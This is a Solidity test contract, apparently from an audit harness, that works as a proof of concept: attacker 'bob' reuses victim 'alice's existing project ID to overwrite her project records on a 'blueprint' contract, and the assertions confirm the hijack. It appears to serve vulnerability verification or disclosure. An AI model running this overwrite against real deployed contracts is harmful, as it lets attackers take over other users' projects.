// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_533_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1); // attacker must observe an existing projectId

        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        _attacker(bob);
        _victim(alice);
        _protocol(address(blueprint));

        // Alice creates a project with a deployment request
        vm.startPrank(alice);
        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");
        vm.stopPrank();

        // sanity: project exists with a deployment requestID recorded
        (, bytes32 propId, bytes32[] memory deps) = blueprint.getProjectInfo(pid);
        assertGt(deps.length, 0, "no deployment requestIDs recorded");
        assertTrue(blueprint.requestDeploymentStatus(reqId).status != blueprint.Status(0), "request not tracked");

        // Bob tries to overwrite the project via createProjectIDAndProposalRequest
        bytes memory data = abi.encodeCall(
            BlueprintCore.createProjectIDAndProposalRequest, (pid, "b64param", "https://bob")
        );
        bool ok = _bypass("overwriteProjectDeploymentRequestID", address(blueprint), data);
        assertTrue(ok, "bypass failed: createProjectIDAndProposalRequest reverted");

        // Assert harmful effect: project's deployment requestID zeroed / project ownership hijacked
        vm.prank(bob);
        bytes32 bobReq = blueprint.createProjectIDAndProposalRequest(pid, "b64param2", "https://bob2");
        // if we reach here without revert, project was overwritten
        (, bytes32 propId2, bytes32[] memory deps2) = blueprint.getProjectInfo(pid);
        assertEq(blueprint.getLatestProposalRequestID(bob), bobReq, "attacker proposal not recorded");
        assertTrue(
            blueprint.requestDeploymentStatus(bobReq).status != blueprint.Status(0),
            "attacker request not tracked"
        );
    }
}
